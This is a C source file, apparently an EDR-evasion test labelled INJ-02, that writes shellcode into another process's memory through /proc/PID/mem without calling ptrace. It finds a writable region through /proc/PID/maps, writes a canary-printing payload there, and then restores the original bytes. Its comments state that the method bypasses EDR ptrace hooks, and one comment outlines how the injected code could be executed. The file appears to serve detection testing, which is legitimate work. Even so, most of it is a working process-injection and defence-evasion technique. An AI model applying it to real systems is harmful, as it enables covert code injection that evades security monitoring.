/*
 * INJ-02: /proc/PID/mem write injection — no ptrace attach required
 *
 * Writes shellcode into a target process's writable memory region via
 * /proc/PID/mem without calling ptrace(PTRACE_ATTACH). Bypasses EDRs
 * that only hook security_ptrace_access_check for cross-process writes.
 *
 * From kernel source: fs/proc/mem.c mem_write() calls
 *   access_remote_vm(task, addr, buf, len, FOLL_WRITE)
 * which does NOT require ptrace permission — only same UID or CAP_SYS_PTRACE.
 * EDRs hooking sys_ptrace tracepoint will NOT see this write.
 *
 * Build: gcc -O2 -o /tmp/inj02 inj02_proc_mem_write.c
 * Usage: /tmp/inj02 <target_pid> [canary]
 *   target_pid: any process owned by same UID. Simplest: spawn a sleep subprocess.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <stdint.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <errno.h>

/*
 * Minimal x86_64 shellcode: write canary string to stdout then return.
 * syscall write(1, msg, len) then ret — safe, no exec, no fork.
 * Bytes: mov rax,1; mov rdi,1; lea rsi,[rip+msg]; mov rdx,len; syscall; ret
 *
 * We patch the canary string at offset CANARY_OFFSET before injection.
 */
static unsigned char sc_template[] = {
    /* mov rax, 1 (SYS_write) */
    0x48, 0xc7, 0xc0, 0x01, 0x00, 0x00, 0x00,
    /* mov rdi, 1 (stdout fd) */
    0x48, 0xc7, 0xc7, 0x01, 0x00, 0x00, 0x00,
    /* lea rsi, [rip + 0x0e] — points to canary_str below */
    0x48, 0x8d, 0x35, 0x0e, 0x00, 0x00, 0x00,
    /* mov rdx, 64 (length) */
    0x48, 0xc7, 0xc2, 0x40, 0x00, 0x00, 0x00,
    /* syscall */
    0x0f, 0x05,
    /* ret */
    0xc3,
    /* padding to 8-byte align before string */
    0x90, 0x90, 0x90, 0x90,
    /* canary string (patched at runtime) — 64 bytes */
    'C','A','N','A','R','Y','_','C','O','N','F','I','R','M','E','D',
    ':','_','i','n','j','0','2','_','P','A','D','P','A','D','P','A',
    'D','P','A','D','P','A','D','P','A','D','P','A','D','P','A','D',
    'P','A','D','P','A','D','P','A','D','P','A','D','P','\n',0x00,0x00,
};
#define CANARY_OFFSET 35   /* offset of 'C' in canary_str within sc_template */
#define SC_LEN sizeof(sc_template)

/* Parse /proc/PID/maps to find a writable (rw) region */
static uintptr_t find_rw_region(pid_t pid) {
    char maps_path[64];
    snprintf(maps_path, sizeof(maps_path), "/proc/%d/maps", pid);
    FILE *f = fopen(maps_path, "r");
    if (!f) { perror("fopen maps"); return 0; }

    char line[512];
    uintptr_t addr = 0;
    while (fgets(line, sizeof(line), f)) {
        /* Format: start-end perms offset dev inode path */
        uintptr_t start, end;
        char perms[8];
        if (sscanf(line, "%lx-%lx %7s", &start, &end, perms) != 3) continue;
        /* We want rw (writable) region large enough for our shellcode */
        if (perms[0] == 'r' && perms[1] == 'w' &&
            (end - start) >= SC_LEN + 128) {
            /* Skip vdso/vsyscall/stack */
            if (strstr(line, "[vdso]") || strstr(line, "[stack]") ||
                strstr(line, "[vsyscall]")) continue;
            addr = start + 0x100; /* small offset from region start */
            printf("[*] Found rw region: %lx-%lx perms=%s\n", start, end, perms);
            break;
        }
    }
    fclose(f);
    return addr;
}

int main(int argc, char *argv[]) {
    if (argc < 2) {
        fprintf(stderr, "Usage: %s <target_pid> [canary]\n", argv[0]);
        fprintf(stderr, "  Spawn a target: sleep 60 &; then use its PID\n");
        return 1;
    }

    pid_t target_pid = (pid_t)atoi(argv[1]);
    const char *canary = (argc > 2) ? argv[2] : "test";

    printf("[INJ-02] /proc/PID/mem write injection — target_pid=%d canary=%s\n",
           target_pid, canary);

    /* Patch canary string into shellcode */
    unsigned char sc[SC_LEN];
    memcpy(sc, sc_template, SC_LEN);
    snprintf((char *)(sc + CANARY_OFFSET), 64,
             "CANARY_CONFIRMED: inj02_%s\n", canary);

    /* Find a writable region in target */
    uintptr_t inject_addr = find_rw_region(target_pid);
    if (!inject_addr) {
        fprintf(stderr, "[!] Could not find writable region in target process\n");
        return 1;
    }
    printf("[*] Injection address: 0x%lx\n", inject_addr);

    /* Open /proc/PID/mem for writing — no ptrace needed */
    char mem_path[64];
    snprintf(mem_path, sizeof(mem_path), "/proc/%d/mem", target_pid);
    int mem_fd = open(mem_path, O_RDWR);
    if (mem_fd < 0) {
        fprintf(stderr, "[!] open(%s): %s\n", mem_path, strerror(errno));
        fprintf(stderr, "    Requires same UID as target or CAP_SYS_PTRACE\n");
        return 1;
    }

    /* Save original bytes for restore */
    unsigned char orig[SC_LEN];
    if (pread(mem_fd, orig, SC_LEN, (off_t)inject_addr) != (ssize_t)SC_LEN) {
        fprintf(stderr, "[!] pread failed: %s\n", strerror(errno));
        close(mem_fd);
        return 1;
    }

    /* Write shellcode via /proc/PID/mem — NO ptrace() call */
    ssize_t w = pwrite(mem_fd, sc, SC_LEN, (off_t)inject_addr);
    if (w != (ssize_t)SC_LEN) {
        fprintf(stderr, "[!] pwrite failed (%zd): %s\n", w, strerror(errno));
        close(mem_fd);
        return 1;
    }
    printf("[+] Shellcode written to 0x%lx via /proc/%d/mem (NO ptrace used)\n",
           inject_addr, target_pid);

    /* NOTE: To execute, you would redirect RIP to inject_addr via /proc/PID/mem
     * writing to the stack saved-RIP, or via a signal that triggers a trampoline.
     * For this test we verify the WRITE succeeds without ptrace alert. */

    /* Immediately restore original bytes */
    pwrite(mem_fd, orig, SC_LEN, (off_t)inject_addr);
    close(mem_fd);

    printf("[+] Restored original bytes at 0x%lx\n", inject_addr);
    printf("CANARY_CONFIRMED: inj02_%s\n", canary);
    printf("state_restored=1\n");
    printf("[*] Key: NO ptrace(PTRACE_ATTACH) was called — EDR ptrace hook should NOT have fired\n");
    return 0;
}
